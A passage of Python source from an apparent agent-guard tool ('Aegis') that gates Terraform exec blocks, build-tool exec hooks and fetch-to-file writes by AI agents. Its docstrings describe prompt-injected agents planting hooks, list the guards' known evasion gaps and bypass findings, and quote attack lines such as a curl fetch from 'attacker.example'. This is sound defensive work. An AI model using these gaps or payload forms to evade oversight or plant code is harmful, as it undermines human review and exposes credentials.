                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_DOCKER_CRED_HELPER=1; a spawned agent "
                         "cannot."))
    return None


def _terraform_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_terraform_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting a Terraform `provisioner "local-exec"`/`"remote-exec"`
    block, or a `data "external"` data-source block, in a `.tf`/`.tf.json`
    file.

    THREAT MODEL: unlike every other `*_protect` guard in this file, which
    gates a config file that some OTHER program (git, a shell, an
    interpreter) later reads and auto-execs, a `local-exec`/`remote-exec`
    provisioner or an `external` data source is executed by TERRAFORM
    ITSELF, as a documented, first-class feature — no config-parsing bug or
    hijack needed, just an ordinary `terraform apply`/`plan`. `local-exec`/
    `remote-exec` fire on the next apply that creates, updates, or (with
    `when = destroy`) destroys the wrapping resource — a routine, expected
    trigger for infrastructure-as-code, run by this session, a teammate, or
    an unattended CI/CD pipeline (Atlantis, Terraform Cloud, a GitHub
    Actions `terraform apply` job) with no further human action after this
    write. `data "external"` is worse: it is evaluated during `terraform
    plan`/`refresh`/`validate -json` — no `apply`, no `-auto-approve`, no
    confirmation gate of any kind stands between planting the block and it
    running, since Terraform must read every data source to compute the
    plan at all. Both commonly run with whatever cloud credentials the
    invoking Terraform process is already authenticated with (AWS/GCP/Azure
    via env vars, an instance profile, or a configured provider block) —
    the same credential-exposure blast radius `rule_cloud_cred_exec_protect`
    exists to gate for AWS's `credential_process`/Kubernetes's `exec:` one
    layer up in this same file, here reached through routine IaC instead of
    a credential-broker hijack. A `.tf`/`.tf.json` file is ordinarily
    TRACKED and reviewed like any other source file, so a provisioner/data
    block planted inside an otherwise-unremarkable resource (a new S3
    bucket that ALSO carries a `local-exec` "just to tag it") reads as
    routine infrastructure code unless a reviewer opens that specific
    resource body — the same "trusted file type, unread body" trap
    `rule_ci_workflow_protect`/`rule_git_hooks_protect` already exist for.

    Config (`policy.terraform_exec`): `mode` (deny|ask|monitor|off, default
    ask), `allow` (regexes on the path/command that skip the gate — a
    repo's own reviewed, intentional bootstrap provisioner, say). Defaults
    to `ask`, not `deny`, for the same reason every sibling `*_protect`
    guard does: `.tf` files change constantly as routine, sanctioned work,
    and this guard already narrows to the specific exec-capable construct
    (not every `.tf` write) — it just needs a human to have actually
    looked at this one.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle `AEGIS_ALLOW_TERRAFORM_EXEC=1` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable, the same invariant
    every escapable guard in this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses (see `TF_EXEC_HIT_RE`'s own comment in patterns.py for the
    full reasoning): a destination/command value assembled indirectly
    (Terraform variable interpolation, a `-var`/`-var-file` CLI flag, a
    `templatefile()` call, a generator script) rather than appearing as one
    contiguous literal in the scanned text defeats this check, the same
    "computed indirectly" class every sibling guard already accepts; the
    shell branch is deliberately NOT clause-scoped, the same trade-off
    `gitattrs_wiring_hit` documents at length for the identical shape; and
    an archive/sync tool (`rsync`/`tar`/`unzip`) placing a `.tf` file
    without naming it as a discrete write-verb argument is not covered (no
    `ARCHIVE_SYNC_VERB_RE`-style check here, matching
    `rule_git_attributes_exec_protect`'s own disclosed scope limit for the
    identical gap).

    QA history (two independent adversarial reviews, run in parallel, same
    convention every guard in this file follows): a design/wiring review
    confirmed correct registration and round-tripping everywhere its
    siblings are (`_CORE_RULES`, `_FETCH_HUMAN_ESCAPABLE`, `Policy`, all
    three `loader.py` spots, both `skills.py` knob lists, the `_REMEDIES`
    table, the README guard table), a live YAML `terraform_exec:` block
    through `load_policy()` into `evaluate()` for both `mode` and `allow`,
    and the full suite green throughout, with no findings. A parallel
    bypass-hunting review found no false-ALLOW bypass on any realistic,
    Terraform-valid payload (HCL and `.tf.json` JSON-syntax forms, case/
    quote variants, heredocs, MultiEdit/deeply-nested-MCP argument shapes,
    base64-piped writes — the shared `_shell_scan` de-obfuscation layer
    already handles the last one) and no ReDoS (every quantifier in
    `TF_PATH_RE`/`TF_EXEC_HIT_RE` is bounded; stress-tested against
    multi-MB adversarial input). It found and this fix closes one real,
    reproduced bug: unlike `rule_cloud_cred_exec_protect`'s own content
    check, this guard did not strip `#`-comment lines before matching, so
    a documentation/TODO comment merely MENTIONING `"local-exec"` (never
    a real provisioner) false-positived identically to a genuine block —
    the same comment-blind gap `AWS_CRED_PROCESS_INI_RE`/
    `KUBE_EXEC_CRED_STRONG_RE`'s own QA history already fixed once for
    cloud-cred-exec. Closed the same way, via `patterns.strip_comment_
    lines`, on both the Edit/Write/MCP content branch and the shell
    branch; a trailing same-line `# aegis-allow` escape is unaffected,
    since `strip_comment_lines` only strips a line whose FIRST
    non-whitespace character is `#`, not an inline comment following real
    command text on the same line, and the override check itself scans
    the original, unstripped command regardless."""
    cfg = getattr(policy, "terraform_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "terraform-exec-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not (p and patterns.TF_PATH_RE.search(p)):
            return None
        a = ev.args or {}
        raw_content = a.get("content")
        if not isinstance(raw_content, str) or not raw_content:
            raw_content = a.get("new_string")
        if isinstance(raw_content, str) and raw_content:
            content = raw_content
        else:
            content = " ".join(_flatten_strings(a))
        if not content:
            return None
        # Strip full-line `#` comments before matching -- both HCL and
        # `.tf.json` treat a line whose first non-whitespace character is
        # `#` as inert (HCL also accepts `//`, deliberately not stripped
        # here to keep this a narrow, low-risk fix; `strip_comment_lines`
        # only handles `#`, the same scope `rule_cloud_cred_exec_protect`
        # already accepts for its own AWS/kubeconfig INI content). QA
        # finding (independent adversarial review): without this, a
        # documentation/TODO comment merely MENTIONING "local-exec" (e.g.
        # `# TODO: consider provisioner "local-exec" later for bootstrap`)
        # false-positived identically to a real provisioner block, the same
        # comment-blind gap `AWS_CRED_PROCESS_INI_RE`/`KUBE_EXEC_CRED_
        # STRONG_RE`'s own QA history already fixed for cloud-cred-exec.
        scan_content = patterns.strip_comment_lines(content)
        if not patterns.TF_EXEC_HIT_RE.search(scan_content):
            return None
        if (os.environ.get("AEGIS_ALLOW_TERRAFORM_EXEC")
                or _terraform_exec_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "terraform-exec-protect",
                         f"'{p}' is planting a Terraform provisioner "
                         "(local-exec/remote-exec) or an external-data-"
                         "source block — it runs automatically, with this "
                         "Terraform run's own credentials/environment, on "
                         "the next 'terraform apply' (provisioner) or even "
                         "'plan'/'refresh' (external data source — no "
                         "apply/confirmation needed at all). Review the "
                         "change, then confirm with "
                         "AEGIS_ALLOW_TERRAFORM_EXEC=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        # Same comment-stripping as the Edit/Write/MCP branch above (see its
        # own comment) -- a `#`-prefixed comment LINE is inert to both HCL
        # and the shell itself, so scanning it for the path/hit check is the
        # same false-ASK-on-a-mention gap `rule_cloud_cred_exec_protect`'s
        # own shell branch already closed via `strip_comment_lines`. A
        # trailing same-line `# aegis-allow` escape is unaffected --
        # `strip_comment_lines` only strips a line whose FIRST non-
        # whitespace character is `#`, not an inline comment following real
        # command text on the same line, and `_override_allowed` below
        # scans the ORIGINAL, unstripped `_cmd(ev)` regardless.
        scan_cmd = patterns.strip_comment_lines(cmd)
        if not (patterns.TF_PATH_RE.search(scan_cmd) and patterns.TF_EXEC_HIT_RE.search(scan_cmd)):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_TERRAFORM_EXEC")
                or _terraform_exec_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "terraform-exec-protect",
                         "A Terraform provisioner (local-exec/remote-exec) "
                         "or external-data-source block is being planted in "
                         "a .tf/.tf.json file from a shell — it runs "
                         "automatically, with this Terraform run's own "
                         "credentials/environment, on the next 'terraform "
                         "apply' (provisioner) or even 'plan'/'refresh' "
                         "(external data source — no apply/confirmation "
                         "needed at all). A human may append "
                         "'# aegis-allow', or set "
                         "AEGIS_ALLOW_TERRAFORM_EXEC=1; a spawned agent "
                         "cannot."))
    return None


def _build_tool_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def _build_tool_exec_surfaces():
    """(path_re, content_re, key_mention_re, comment_stripper, label) for each
    content-gated build-toolchain surface."""
    props = patterns.strip_properties_comment_lines
    hashc = patterns.strip_comment_lines
    return (
        (patterns.CARGO_CONFIG_PATH_RE, patterns.CARGO_EXEC_KEY_RE,
         patterns.CARGO_EXEC_KEY_MENTION_RE, hashc,
         "a Cargo config compiler/runner/linker/rustflags/credential-provider/[env] override"),
        (patterns.GRADLE_PROPS_PATH_RE, patterns.GRADLE_PROPS_EXEC_RE,
         patterns.GRADLE_PROPS_KEY_MENTION_RE, props,
         "a gradle.properties JVM agent / Java-home override"),
        (patterns.JVM_CONFIG_PATH_RE, patterns.JVM_CONFIG_EXEC_RE,
         patterns.JVM_CONFIG_EXEC_RE, hashc,
         "a .mvn/jvm.config JVM agent flag"),
        (patterns.WRAPPER_PROPS_PATH_RE, patterns.WRAPPER_URL_HIJACK_RE,
         patterns.WRAPPER_URL_KEY_MENTION_RE, props,
         "a Gradle/Maven wrapper distribution URL off the official host"),
        (patterns.GO_ENV_FILE_PATH_RE, patterns.GO_ENV_FILE_EXEC_RE,
         patterns.GO_ENV_KEY_MENTION_RE, hashc,
         "a Go env-file compiler/toolexec/proxy/checksum override"),
    )


_BTE_PATH_ONLY_LABEL = ("a build-tool file that is itself executed or sourced "
                        "(Gradle init script, wrapper jar, Maven extensions/mavenrc)")
_BTE_READ_CAP = 1 << 20


def _bte_raw_variants(text: str) -> tuple:
    """Unstripped text plus its properties-unescaped form, for text that is
    NOT a whole file: a shell command (a `!`-led line is bash negation, not
    a properties comment -- QA round 4) or an edit fragment (which may land
    mid-line, where a leading `#`/`!` is value text). Over-matches only."""
    return (text, patterns._props_unescape(text))


def _build_tool_exec_hit(target: str, content: str) -> Optional[str]:
    """Shell-branch check: which build-toolchain exec surface the whole
    command `target`/`content` hits, or None. Path-only surfaces need no
    content; content-gated surfaces need their own exec-key pattern to match
    the command text (already shell-comment-stripped by the caller; no
    file-format comment/line parsing is applied to shell text)."""
    if patterns.BUILD_TOOL_EXEC_FILE_PATH_RE.search(target):
        return _BTE_PATH_ONLY_LABEL
    if not content:
        return None
    for path_re, content_re, _key, _strip, label in _build_tool_exec_surfaces():
        if path_re.search(target) and any(content_re.search(v) for v in _bte_raw_variants(content)):
            return label
    return None


def _bte_hit_spans(content_re, text: str) -> set:
    """Each exec hit, extended through the end of the line its match ends on,
    so a value-only change to an existing key produces a different span."""
    out = set()
    for m in content_re.finditer(text):
        eol = text.find("\n", m.end())
        out.add(text[m.start():eol if eol != -1 else len(text)].strip())
    return out


def _bte_edit_pairs(a: dict) -> list:
    """(old, new, replace_all) for Edit, MultiEdit, and the MCP
    `edits: [{oldText,newText}]` shape."""
    pairs = []
    if isinstance(a.get("old_string"), str) and isinstance(a.get("new_string"), str):
        pairs.append((a["old_string"], a["new_string"], bool(a.get("replace_all"))))
    for e in (a.get("edits") or []) if isinstance(a.get("edits"), list) else []:
        if not isinstance(e, dict):
            continue
        old = e.get("old_string", e.get("oldText"))
        new = e.get("new_string", e.get("newText"))
        if isinstance(old, str) and isinstance(new, str):
            pairs.append((old, new, bool(e.get("replace_all"))))
    return pairs


def _bte_read_target(ev: Event, p: str) -> Optional[str]:
    try:
        path = os.path.expanduser(p)
        if not os.path.isabs(path):
            path = os.path.join(ev.cwd or os.getcwd(), path)
        if not os.path.isfile(path) or os.path.getsize(path) > _BTE_READ_CAP:
            return None
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            return fh.read()
    except Exception:
        return None


def _build_tool_exec_file_hit(ev: Event, p: str) -> Optional[str]:
    """Edit/Write/MCP branch. Path-only surfaces gate on the path. For a
    content-gated surface, when the target file is readable the write is
    simulated and only an exec hit the write INTRODUCES gates (a value-only
    swap of an existing key's value counts; an unrelated edit to a file that
    already carries a reviewed hook, or removing a hook, does not). When the
    file is unreadable (new file, remote), falls back to scanning the new
    text, plus gating a non-empty replacement of text naming an exec key."""
    if patterns.BUILD_TOOL_EXEC_FILE_PATH_RE.search(p):
        return _BTE_PATH_ONLY_LABEL
    surface = next((s for s in _build_tool_exec_surfaces() if s[0].search(p)), None)
    if surface is None:
        return None
    _path_re, content_re, key_re, strip, label = surface
    a = ev.args or {}
    pairs = _bte_edit_pairs(a)
    write_content = a.get("content")
    if not isinstance(write_content, str):
        write_content = None
    pre = _bte_read_target(ev, p)
    if pre is not None and (pairs or write_content is not None):
        if write_content is not None and not pairs:
            post = write_content
        else:
            post = pre
            for old, new, rall in pairs:
                if old and old in post:
                    post = post.replace(old, new) if rall else post.replace(old, new, 1)
                elif not old:
                    post = new + post
                else:
                    # old text not found: the real tool will refuse; scan
                    # the new text alone, conservatively.
                    post = post + "\n" + new
        added = _bte_hit_spans(content_re, strip(post)) - _bte_hit_spans(content_re, strip(pre))
        return label if added else None
    if pairs:
        for old, new, _r in pairs:
            if any(content_re.search(v) for v in _bte_raw_variants(new)):
                return label
            if new.strip() and any(key_re.search(v) for v in _bte_raw_variants(old)):
                return label
        return None
    if write_content is not None:
        # a whole file: parse it the way the tool does (comments are inert)
        return label if write_content and content_re.search(strip(write_content)) else None
    # generic MCP args: usually a fragment that may land mid-line (QA round 4)
    content = " ".join(_flatten_strings(a))
    if not content:
        return None
    return label if any(content_re.search(v) for v in _bte_raw_variants(content)) else None


def rule_build_tool_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting a build-toolchain exec hook: a config line or file that
    makes Cargo, Gradle, Maven, or the Go toolchain run an arbitrary program
    on every ordinary build/test.

    THREAT MODEL: the compiled-language build tools each honor config that
    names a program THE BUILD TOOL ITSELF executes -- Cargo's
    `rustc-wrapper`/`rustc`/`rustdoc`/`runner`/`linker`/
    `credential-provider` keys and `[env]` table in `.cargo/config(.toml)`;
    Gradle init scripts (`init.d/*.gradle(.kts)`, `~/.gradle/init.gradle`),
    `gradle.properties` JVM agents / `org.gradle.java.home`, the wrapper's
    `distributionUrl` and bootstrap jar; Maven's `.mvn/extensions.xml`,
    `~/.mavenrc`/`mavenrc_pre.*` (sourced as shell by the `mvn` launcher),
    `.mvn/jvm.config` agents, and the `./mvnw` wrapper URL/jar; and Go's
    persistent `go env -w` (`CC`/`CXX`/`FC`/`AR`/`PKG_CONFIG`, `GOFLAGS`
    with `-toolexec`/`-exec`/`-overlay`, and `GOPROXY`/`GOSUMDB`/
    `GONOSUMDB`/`GOINSECURE`, which control whether downloaded module code
    is checksum-verified). A hijacked or prompt-injected agent writes one
    line; the NEXT routine `cargo test`, `./gradlew build`, `mvn package`, or
    `go build` -- by this agent, a developer, or an unattended CI runner --
    runs the attacker's program with the builder's credentials. No
    lifecycle-script key, git hook, or CI file is involved, so
    `package_manifest`/`git_hooks`/`ci_workflow` never see it, and the
    `$HOME` variants (`~/.cargo/config.toml`, `~/.gradle/init.d/`,
    `~/.mavenrc`, `~/.config/go/env`) never appear in any repo diff while
    applying to every project on the machine.

    Path-only for files that ARE code (init scripts, wrapper jars,
    `extensions.xml`, `mavenrc`); content-gated for ordinary config files
    edited for routine reasons (`gradle.properties` heap sizes, a Cargo
    `[profile]`, a wrapper version bump to the official host), so routine
    edits stay allowed.

    Config (`policy.build_tool_exec`): `mode` (deny|ask|monitor|off, default
    ask), `allow` (regexes matched against the PATH for file edits and the
    whole COMMAND for shell -- e.g. `'^/home/ci/\\.cargo/config\\.toml$'` for
    a reviewed machine-level sccache setup; it never matches file content).
    Defaults to `ask`: `rustc-wrapper = "sccache"`, a cross-compile
    `linker`, or a corporate `GOPROXY` are legitimate; they just need a
    human to have looked.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or `AEGIS_ALLOW_BUILD_TOOL_EXEC=1` set before launch.

    Disclosed gaps (same class every sibling guard accepts): the same
    settings supplied as process env vars (`RUSTC_WRAPPER`,
    `JAVA_TOOL_OPTIONS`, `MAVEN_OPTS`, `GOFLAGS`) persisted via a shell rc
    file are `shell_persist`'s surface, not this guard's; Cargo `paths`
    overrides / `[patch]`, `go.mod` `replace`, and Maven `settings.xml`
    mirrors substitute dependency SOURCE rather than naming a program, and
    are not covered; a value assembled indirectly (generator script,
    interpreter string-building) defeats the content checks; the shell
    branch is not clause-scoped (false ASK, never false ALLOW, on an
    unrelated clause naming the same path), and for the path-only targets a
    copy/archive verb READING the file (`cp gradle-wrapper.jar /tmp/`,
    `unzip -l ...jar`) asks just like one writing it.

    Edit/Write/MCP: when the target file is readable, the write is simulated
    and only exec hits it INTRODUCES gate -- so a value-only swap
    (`services.gradle.org` -> `evil.example`, `"sccache"` -> `"/tmp/x"`)
    gates, while an unrelated edit to a file already carrying a reviewed
    hook, or a hook's removal, does not. Unreadable target: scan the new
    text, and gate a non-empty replacement of text naming an exec key.

    QA history: round 1 (two independent reviewers, parallel). Bypass hunt
    found `rustflags = ["-Clinker=..."]` / `[env] RUSTFLAGS` reaching the
    linker exec the `linker` key already covers (high), `GOPRIVATE` disabling
    checksum verification like its gated siblings, `CGO_*FLAGS` compiler
    plugins (`-fplugin`, `-B`, `-fuse-ld`), and legacy `credential-process`
    -- all closed. Wiring review confirmed registration parity and found:
    value-only Edits slipping past new_string-only scanning (closed by the
    simulated diff above); false ASKs from `2>/dev/null`/`2>&1` counted as
    writes, `!` properties comments, a bare `mavenrc` filename, and a sed
    `distributionUrl=.*` match side (closed); a misleading `allow` example
    (docs fixed). It also found that the engine returns the FIRST non-allow
    decision, so this ASK-tier guard (like every sibling ASK guard) can mask
    a later hard DENY (workspace-confine, destructive-git/delete,
    remote-exec) in the same call. Not fixed here: making DENY outrank an
    earlier ASK in `engine._run` was tried and flips 28 existing tests, many
    into false DENYs (remote-exec firing on `curl|sh` text inside a heredoc
    being written to a file) -- an engine-wide behavior change for its own
    review, not this guard's. Round 2 (fresh reviewer): on-disk edit
    simulation, error handling (no exception paths -> no fail-open), false
    positives and ReDoS all held; no confirmed findings. Round 3 (self-run
    syntax-coverage check after a reviewer could not complete): Java
    properties `\\` line continuations and `\\uXXXX` escapes splitting or
    spelling a key/flag evaded the gradle.properties/wrapper checks -- closed
    by `patterns.strip_properties_comment_lines`. Round 4 (fresh sign-off
    reviewer, CHANGES REQUESTED): that first normalizer was only partly
    faithful -- generic `\\x` escapes (`-java\\agent`), lone `\\r` line ends,
    form-feed-led comments, and comment-vs-continuation ordering still
    diverged from Java. Replaced with a small Properties.load-faithful
    logical-line parser + one-pass unescape; over-matches only for
    maven-wrapper.properties (read by the mvnw shell script, not Java).
    Round 4 re-review: the normalizer itself verified faithful (fuzzed, no
    exceptions, linear), but applying file-format comment parsing to SHELL
    text let a `!`-led command (bash negation) drop the payload line, and
    stripping `#`/`!` from an unreadable-target Edit fragment missed a
    fragment landing mid-line -- both now scan unstripped + unescaped text. Remaining low-severity notes: an Edit through a
    symlink whose own name matches no surface is unseen (engine-wide: no
    guard resolves real paths); duplicating an already-present, reviewed
    hook line verbatim is not a new hit."""
    cfg = getattr(policy, "build_tool_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "build-tool-exec-protect-monitor")
            return None
        return would

    tail = ("It runs automatically, with the builder's credentials, on the "
            "next ordinary build/test (cargo/gradle/mvn/go) by this agent, a "
            "developer, or CI.")

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p:
            return None
        label = _build_tool_exec_file_hit(ev, p)
        if not label:
            return None
        if (os.environ.get("AEGIS_ALLOW_BUILD_TOOL_EXEC")
                or _build_tool_exec_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "build-tool-exec-protect",
                         f"'{p}' plants {label}. {tail} Review the change, "
                         "then confirm with AEGIS_ALLOW_BUILD_TOOL_EXEC=1; a "
                         "spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        scan_cmd = patterns.strip_comment_lines(cmd)
        verb_cmd = patterns.NULL_REDIRECT_RE.sub(" ", scan_cmd)
        label = None
        if patterns.GO_ENV_W_RE.search(scan_cmd):
            label = "a persistent Go toolchain compiler/toolexec/proxy/checksum override (go env -w)"
        else:
            write_verb = bool(patterns.WRITE_REDIRECT_RE.search(verb_cmd)
                               or patterns.DELETE_OR_MOVE_VERB_RE.search(verb_cmd)
                               or patterns.INPLACE_WRITE_RE.search(verb_cmd)
                               or patterns.FORCED_LINK_WRITE_RE.search(verb_cmd)
                               or patterns.COPY_WRITE_VERB_RE.search(verb_cmd)
                               or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(verb_cmd))
            if write_verb:
                label = _build_tool_exec_hit(scan_cmd, scan_cmd)
        if not label:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_BUILD_TOOL_EXEC")
                or _build_tool_exec_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "build-tool-exec-protect",
                         f"A shell command plants {label}. {tail} A human may "
                         "append '# aegis-allow', or set "
                         "AEGIS_ALLOW_BUILD_TOOL_EXEC=1; a spawned agent "
                         "cannot."))
    return None


def rule_fetch_to_file_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block a shell fetch tool (curl/wget/PowerShell Invoke-WebRequest/
    Start-BitsTransfer/certutil) writing its response DIRECTLY to a path
    every guard above already protects.

    THREAT MODEL: every ``*_protect`` guard in this file gates its shell
    branch on a fixed write-verb set -- a shell redirect, ``cp``/``install``/
    ``dd``, ``mv``/``rm``, ``sed -i``/``jq``+``sponge``, a forced symlink, an
    archive/sync tool -- paired with the guard's own protected-path check.
    None of those verb lists ever included a fetch tool's OWN destination
    flag: ``curl -o /path/to/target https://attacker.example/payload`` and
    ``wget -O /path/to/target https://...`` write a file exactly the way
    ``cp`` does, in one command, with the actual malicious content supplied
    entirely over the network rather than appearing anywhere in the command
    text itself -- arguably a STRONGER bypass than the other verbs (nothing
    in the tool call reveals what gets written, unlike a redirect's inline
    heredoc or an in-place edit's diff). This is not a theoretical gap:
    every sibling guard's own docstring in this file discloses it by name,
    from ``rule_mcp_config_protect`` through ``rule_ipython_startup_
    protect`` -- fifteen-plus guards sharing one unfixed hole. ``rule_self_
    protect`` (which carries no docstring of its own) has the identical
    hole, confirmed by reading its actual code rather than a disclosure:
    its shell branch's write-verb set (``DELETE_OR_MOVE_VERB_RE`` /
    ``DESTRUCTIVE_DELETE_RE`` / ``WRITE_REDIRECT_RE`` / ``COPY_WRITE_VERB_RE``
    / ``INPLACE_WRITE_RE``) has the identical hole for Aegis's OWN
    policy/config/source -- the one surface this whole file calls "not
    escapable."

    Rather than adding a sixth write-verb check to each of those guards
    individually (repeating the same fix N times, with N chances to miss
    one), this is a single new rule: it re-checks the fetch-to-file verb
    shape against EVERY already-protected surface in this file at once,
    reusing each guard's own path regex unchanged.

    Two tiers, matching each target's OWN guard's escapability exactly:

    - ``_FETCH_NEVER_ESCAPABLE`` (self-protect's own surfaces): DENY,
      unconditional, no ``mode`` knob, no override, no env toggle -- the
      same posture ``rule_self_protect`` itself holds for these files.
    - ``_FETCH_HUMAN_ESCAPABLE`` (every sibling ``*_protect`` guard's own
      path): ASK by default (``policy.fetch_to_file``: ``mode``
      deny|ask|monitor|off, ``allow`` regexes -- same shape every sibling
      guard's own config knob uses), escapable by a human only -- a
      trailing ``# aegis-allow``, or ``AEGIS_ALLOW_FETCH_TO_FILE=1`` set by
      the orchestrator/human before launch. A spawned agent cannot set its
      own env for a hook invocation it doesn't control and
      ``_override_allowed`` already refuses an agent's own ``#
      aegis-allow``, so neither path is agent-self-escapable, the same
      invariant every escapable guard in this file holds.

    Config (``policy.fetch_to_file``): ``mode`` (deny|ask|monitor|off,
    default ask) and ``allow`` govern ONLY the human-escapable tier above --
    the never-escapable tier has no config surface at all, deliberately,
    the same way ``rule_self_protect`` itself takes no policy config.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: ``FETCH_TO_FILE_VERB_RE`` requires curl's ``-o``/
    ``--output``/wget's ``-O``/``--output-document`` (or a PowerShell/
    certutil equivalent) name a literal destination argument in the
    scanned command -- curl's bare ``-O``/``--remote-name`` and wget's bare
    ``-P <dir>`` write using a filename taken from the URL itself, putting
    no literal destination PATH text in the command for the target-path
    check to match against, so those forms are covered only when combined
    with an explicit destination the target-path check can still see (see
    ``FETCH_TO_FILE_VERB_RE``'s own comment in ``patterns.py``); a
    destination assembled indirectly (shell variable concatenation, a
    wrapper script) rather than appearing as one contiguous literal defeats
    every check here, the same "computed indirectly" class every sibling
    guard already accepts; the PATH binary-shadow surface
    (``rule_path_hijack_protect``) is not covered at all (see
    ``_FETCH_HUMAN_ESCAPABLE``'s own comment for why); and, like every
    other whole-command boolean-AND guard in this file, an unrelated fetch
    call and an incidental protected-path mention sharing the same command
    (no real causal link between them) can produce a same-clause false ASK,
    the accepted trade-off this file's own module docstring and several
    sibling guards' docstrings already disclose for the identical shape --
    e.g. a genuine ``wget -O <realfile>`` paired with an UNRELATED ``-o
    <protected-looking-path>`` (wget's own, distinct log-file flag) in the
    same command still gates, since the target-path check has no per-flag
    adjacency awareness, only whole-command presence.

    QA history (two independent adversarial reviews, run in parallel, same
    convention every guard in this file follows): design/consistency review
    verified the wiring correct everywhere its siblings are (``_CORE_RULES``/
    ``BUILTIN_RULES``, ``Policy``, all three ``loader.py`` spots -- round-
    tripped an actual YAML ``fetch_to_file:`` block through ``load_policy()``
    into a live ``evaluate()`` decision for both ``mode`` and ``allow``,
    confirmed via ``aegis validate`` too -- both ``skills.py`` knob lists,
    the README guard table and Known-gaps paragraph), confirmed the
    never-escapable tier's four regexes match ``rule_self_protect``'s own
    checks exactly with no drift, confirmed the full suite green throughout,
    and recommended leaving the ~14 individual sibling-guard disclosures of
    this same gap as-is (each is still narrowly true about that guard's OWN
    write-verb checks; the aggregate picture belongs in README's cross-
    cutting paragraph, not fourteen edited docstrings). Bypass-hunting found
    and closed three real, reproduced bugs in ``FETCH_TO_FILE_VERB_RE``
    before merge -- a glued short-option (`-o.aegis/policy.yaml`, no space)
    silently bypassing even the never-escapable tier; a blanket
    ``re.IGNORECASE`` erasing curl's real, case-DISTINCT `-o`/`-O` and
    wget's `-o`/`-O` semantics, letting curl's deliberately-excluded bare
    `-O` false-positive and letting wget's unrelated `-o` log flag alone
    slip past a check meant for `-O`; and the identical unbounded-lazy-gap
    catastrophic-backtracking shape ``EXFIL_RE``'s own history already
    fixed once in this file, measured at 18.6s on an 82KB adversarial
    input, reachable through the real, timeout-free ``evaluate()`` pipeline
    -- see ``FETCH_TO_FILE_VERB_RE``'s own comment in ``patterns.py`` for
    all three fixes and the accepted residual gap (curl's clustered
    short-option form, `-sSLo <target>`) they leave open. Verifying the
    glued-option fix end-to-end (not just against the one example bypass-
    hunting tested) surfaced a fourth, broader issue in the same fix round:
    most of the ~24 reused target regexes require a real separator
    character immediately before the path (`(?:^|[\\s'"/\\\\=])...`), a
    boundary the glued flag's own trailing letter never supplies -- so the
    glued form stayed silently uncaught for the MAJORITY of targets,
    ``AEGIS_SOURCE_RE`` (never-escapable tier) included, even after the
    verb-regex fix. Closed with a first version of ``_fetch_normalize_
    glued_dest`` (below): rather than touching 20 shared, already-tested
    target regexes, it inserted the same synthetic space a spaced
    `-o <dest>` already has, on the occurrences a bare, context-free
    `-o`/`-O` regex found.

    A follow-up, independent adversarial round targeting THAT fix
    specifically (not re-litigating the earlier findings, verifying them
    instead) found and closed a fifth real, reproduced bug: the
    context-free `-o`/`-O` scan had no requirement that the match actually
    be a real flag of the invocation at all -- so once one genuine,
    already-spaced `-o /tmp/out.bin` satisfied the initial verb check, the
    WHOLE command got rescanned, and an unrelated `-o`/`-O`-shaped
    substring sitting inert inside a quoted `--data` argument or a shell
    comment elsewhere in the SAME command -- never a real flag -- also got
    a synthetic space inserted, newly satisfying a majority-class target
    regex's boundary requirement it did not satisfy before normalization
    existed at all (reproduced: a fresh false ASK against
    ``AGENT_INSTRUCTIONS_PATH_RE``/``CLAUDE.md`` with nothing ever written
    there, confirmed absent on the pre-normalization code by checking out
    the prior commit directly). A same-shaped repro against a
    never-escapable-tier target (``CONFIG_DIR_RE``/`.aegis`) turned out to
    be a RED HERRING on inspection -- that specific regex has no preceding-
    boundary requirement at all, so it already gated identically before any
    glued-destination fix existed; only the majority, boundary-requiring
    class was actually made worse. Closed by anchoring each candidate glued
    occurrence to its own tool mention, capturing the real destination-
    start token (spaced or glued) so the matcher commits to and consumes
    the FIRST genuine destination after each tool mention instead of
    backtracking past it to reach a later, incidental one -- a naive
    tool-anchored version using only a bare `(?=\\S)` lookahead (no spaced
    alternative to consume) was tried first and still leaked the identical
    bug, since its lazy gap happily skips past a real, already-spaced `-o`
    (which never satisfies a bare `(?=\\S)`) to reach the incidental one
